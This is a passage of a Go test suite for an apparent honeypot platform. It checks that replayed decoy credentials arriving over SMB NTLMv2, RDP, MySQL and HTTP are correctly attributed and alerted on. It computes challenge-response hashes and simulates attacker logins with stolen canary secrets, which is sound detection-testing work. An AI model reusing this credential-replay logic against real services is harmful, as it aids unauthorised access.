			"nt_response":      computeNTLMv2AuthResponse("WrongSMBPass!99", "Administrator", "CORP", serverChallenge, clientBlob),
		},
		"tags": []string{"smb"},
	})
	var wrongSMBRow store.AttackEvent
	_ = api.db.First(&wrongSMBRow, "event_id = ?", wrongSMBEv).Error
	if strings.Contains(string(wrongSMBRow.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("wrong SMB NTLMv2 response falsely triggered canary-pivot")
	}

	// Correct NTLMv2 response (client computed with domain="" while packet carries workstation/domain="WORKGROUP" -> exercises domain="" fallback!).
	hitSMBEv := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": hitSMBEv, "service": "smb", "event_type": "smb.authentication", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.82", "port": 44502},
		"dst": map[string]any{"ip": "192.0.2.42", "port": 445},
		"payload": map[string]any{
			"username":         smbUser,
			"domain":           "WORKGROUP",
			"server_challenge": hex.EncodeToString(serverChallenge),
			"nt_response":      computeNTLMv2AuthResponse(smbPlain, smbUser, "", serverChallenge, clientBlob),
		},
		"tags": []string{"smb"},
	})
	_, smbView := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+hitSMBEv, nil)
	smbAttr, ok := smbView["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || smbAttr["breadcrumb_id"] != smbBCID || smbAttr["matched_field"] != "ntlmv2_challenge" {
		t.Fatalf("expected ntlmv2_challenge attribution to %s, got %+v", smbBCID, smbView["data"])
	}
}

func TestRDPMstshash9CharTruncatedUsernameAttribution(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	sourceNode := store.Node{Base: store.NewBase(), Name: "win-jump-01", IP: "192.0.2.15", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "rdp-pot-01", IP: "192.0.2.45", Status: "online"}
	_ = api.db.Create(&sourceNode).Error
	_ = api.db.Create(&targetNode).Error

	code, r1 := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "RDP Jump Canary 1",
		"token_kind":     "rdp_profile",
		"username":       "rdp_7a8b9_alpha",
		"source_node_id": sourceNode.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create rdp canary 1 status=%d resp=%v", code, r1)
	}
	bc1ID := r1["data"].(map[string]any)["breadcrumb"].(map[string]any)["id"].(string)

	// 1. Unambiguous 9-char mstshash ("rdp_7a8b9") must attribute to bc1ID!
	ev1 := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": ev1, "service": "rdp", "event_type": "rdp.username", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.91", "port": 50100},
		"dst": map[string]any{"ip": "192.0.2.45", "port": 3389},
		"payload": map[string]any{
			"username": "rdp_7a8b9",
			"source":   "mstshash-cookie",
		},
		"tags": []string{"rdp"},
	})
	_, ev1Doc := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+ev1, nil)
	attr1, ok := ev1Doc["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || attr1["breadcrumb_id"] != bc1ID {
		t.Fatalf("expected unambiguous 9-char mstshash to match %s, got %+v", bc1ID, ev1Doc["data"])
	}

	// 2. Add a second active breadcrumb sharing the same 9-char prefix -> ambiguous, must NOT match!
	code, r2 := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "RDP Jump Canary 2",
		"token_kind":     "rdp_profile",
		"username":       "rdp_7a8b9_bravo",
		"source_node_id": sourceNode.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create rdp canary 2 status=%d resp=%v", code, r2)
	}
	evAmb := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": evAmb, "service": "rdp", "event_type": "rdp.username", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.91", "port": 50101},
		"dst": map[string]any{"ip": "192.0.2.45", "port": 3389},
		"payload": map[string]any{"username": "rdp_7a8b9", "source": "mstshash-cookie"},
		"tags":    []string{"rdp"},
	})
	var ambRow store.AttackEvent
	_ = api.db.First(&ambRow, "event_id = ?", evAmb).Error
	if strings.Contains(string(ambRow.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("ambiguous 9-char mstshash prefix falsely attributed")
	}

	// 3. Generic 9-char "administr" (truncated "administrator") must NEVER match!
	evGen := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": evGen, "service": "rdp", "event_type": "rdp.username", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.91", "port": 50102},
		"dst": map[string]any{"ip": "192.0.2.45", "port": 3389},
		"payload": map[string]any{"username": "administr", "source": "mstshash-cookie"},
		"tags":    []string{"rdp"},
	})
	var genRow store.AttackEvent
	_ = api.db.First(&genRow, "event_id = ?", evGen).Error
	if strings.Contains(string(genRow.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("generic 9-char administr falsely attributed")
	}
}

func TestLegacyEmptyCanaryChallengeHashesNeverFalseMatchAndMySQL8Bounds(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	sourceNode := store.Node{Base: store.NewBase(), Name: "legacy-src-node", IP: "192.0.2.19", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "mysql-smb-pot", IP: "192.0.2.49", Status: "online"}
	_ = api.db.Create(&sourceNode).Error
	_ = api.db.Create(&targetNode).Error

	// 1. Direct unit guard: empty "" and empty-password digests must NEVER verify against any challenge.
	salt := bytes.Repeat([]byte{0x42}, 20)
	emptyStage1 := sha1.Sum(nil) // #nosec G401
	emptyStage2 := sha1.Sum(emptyStage1[:])
	h := sha1.New() // #nosec G401
	_, _ = h.Write(salt)
	_, _ = h.Write(emptyStage2[:])
	scram := h.Sum(nil)
	var emptyMySQLResp [20]byte
	for i := 0; i < 20; i++ {
		emptyMySQLResp[i] = emptyStage1[i] ^ scram[i]
	}
	if verifyMySQLNativeChallenge("", salt, emptyMySQLResp[:]) {
		t.Fatal("empty mysql_native_hash falsely matched challenge")
	}
	if verifyMySQLNativeChallenge(store.EmptyMySQLNativeHashHex, salt, emptyMySQLResp[:]) {
		t.Fatal("empty-password mysql_native_hash falsely matched challenge")
	}

	serverChallenge := []byte{1, 2, 3, 4, 5, 6, 7, 8}
	clientBlob := bytes.Repeat([]byte{0xaa}, 32)
	emptyNTRespHex := computeNTLMv2AuthResponse("", "legacy_db_user", "CORP", serverChallenge, clientBlob)
	emptyNTResp, _ := hex.DecodeString(emptyNTRespHex)
	if verifyNTLMv2Challenge("", "legacy_db_user", "CORP", serverChallenge, emptyNTResp) {
		t.Fatal("empty nt_hash falsely matched NTLMv2 challenge")
	}
	if verifyNTLMv2Challenge(store.EmptyNTHashHex, "legacy_db_user", "CORP", serverChallenge, emptyNTResp) {
		t.Fatal("empty-password nt_hash falsely matched NTLMv2 challenge")
	}

	// 2. Insert a pre-v0.32.0 CanaryBreadcrumb row where MySQLNativeHash and NTHash are empty "".
	legacyBC := store.CanaryBreadcrumb{
		Base:            store.NewBase(),
		Name:            "Pre-v0.32.0 Legacy Breadcrumb",
		DomainID:        store.DefaultNetworkDomainID,
		TokenKind:       "db_password",
		Username:        "root", // generic username so username fallback won't match either
		SecretHash:      sha256Hex("PreV0320UnrecoveredSecret!99"),
		MySQLNativeHash: "",
		NTHash:          "",
		SourceNodeID:    sourceNode.ID,
		SourceNodeName:  sourceNode.Name,
		Status:          "active",
		Revision:        1,
	}
	if err := api.db.Create(&legacyBC).Error; err != nil {
		t.Fatal(err)
	}
	api.invalidateCanaryCache()

	evMySQL := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": evMySQL, "service": "mysql", "event_type": "mysql.login_attempt", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.77", "port": 44100},
		"dst": map[string]any{"ip": "192.0.2.49", "port": 3306},
		"payload": map[string]any{
			"user":          "root",
			"salt":          hex.EncodeToString(salt),
			"auth_response": hex.EncodeToString(emptyMySQLResp[:]),
		},
		"tags": []string{"mysql"},
	})
	var mysqlRow store.AttackEvent
	_ = api.db.First(&mysqlRow, "event_id = ?", evMySQL).Error
	if strings.Contains(string(mysqlRow.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("legacy empty MySQLNativeHash breadcrumb falsely attributed: %s", mysqlRow.Payload)
	}

	evSMB := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": evSMB, "service": "smb", "event_type": "smb.ntlm_auth", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.77", "port": 44101},
		"dst": map[string]any{"ip": "192.0.2.49", "port": 445},
		"payload": map[string]any{
			"username":         "root",
			"domain":           "CORP",
			"server_challenge": hex.EncodeToString(serverChallenge),
			"nt_response":      emptyNTRespHex,
		},
		"tags": []string{"smb"},
	})
	var smbRow store.AttackEvent
	_ = api.db.First(&smbRow, "event_id = ?", evSMB).Error
	if strings.Contains(string(smbRow.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("legacy empty NTHash breadcrumb falsely attributed: %s", smbRow.Payload)
	}

	// 3. Long Decoy ManagedPath (> 1024 chars) clamps Alert.Title (<= 255) and Alert.Description (<= 1024) cleanly for MySQL 8.
	longManagedPath := "/var/lib/honeynet-decoy/" + strings.Repeat("deep_segment_", 95) + ".env"
	longDecoy := store.Decoy{
		Base:         store.NewBase(),
		NodeID:       sourceNode.ID,
		Name:         "deep-path-decoy",
		Type:         "env",
		Config:       []byte(`{"path":"/tmp/short.env"}`),
		ManagedPath:  longManagedPath,
		Status:       "enabled",
		ActualStatus: "monitoring",
	}
	if err := api.db.Create(&longDecoy).Error; err != nil {
		t.Fatal(err)
	}
	code, createdDoc := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "Long Path Alert Clamp Check",
		"token_kind":     "api_token",
		"source_node_id": sourceNode.ID,
		"decoy_id":       longDecoy.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create canary status=%d doc=%v", code, createdDoc)
	}
	plainTok := createdDoc["data"].(map[string]any)["plaintext_token"].(string)
	bcID := createdDoc["data"].(map[string]any)["breadcrumb"].(map[string]any)["id"].(string)

	evLong := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": evLong, "service": "http", "event_type": "web.request", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "2001:db8:85a3::8a2e:370:7334", "port": 51234},
		"dst": map[string]any{"ip": "2001:db8:85a3::8a2e:370:0049", "port": 8443},
		"payload": map[string]any{
			"headers": map[string]any{"Authorization": "Bearer " + plainTok},
		},
		"tags": []string{"web"},
	})
	var pivotAlert store.Alert
	if err := api.db.First(&pivotAlert, "event_id = ? AND rule_id = ?", evLong, "canary_pivot").Error; err != nil {
		t.Fatalf("expected canary_pivot alert for %s: %v", bcID, err)
	}
	if len([]rune(pivotAlert.Title)) > 255 || len([]rune(pivotAlert.Description)) > 1024 {
		t.Fatalf("alert exceeded MySQL 8 VARCHAR bounds: title=%d runes, desc=%d runes",
			len([]rune(pivotAlert.Title)), len([]rune(pivotAlert.Description)))
	}

	// 4. Out-of-range ports (-1 or 70000) are fatally rejected on ingest so check-migration.sh invalid_events never triggers.
	badPortEv := uuid.NewString()
	ingestCode, ingestResp := ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": badPortEv, "service": "http", "event_type": "web.request", "ts": time.Now().Unix(),
		"src":     map[string]any{"ip": "198.51.100.88", "port": 70000},
		"dst":     map[string]any{"ip": "192.0.2.49", "port": 80},
		"payload": map[string]any{"path": "/"},
		"tags":    []string{"web"},
	})
	rejects, _ := ingestResp["data"].(map[string]any)["reject"].([]any)
	if ingestCode != http.StatusOK || len(rejects) != 1 {
		t.Fatalf("expected out-of-range port event to be rejected, code=%d got=%+v", ingestCode, ingestResp)
	}
}
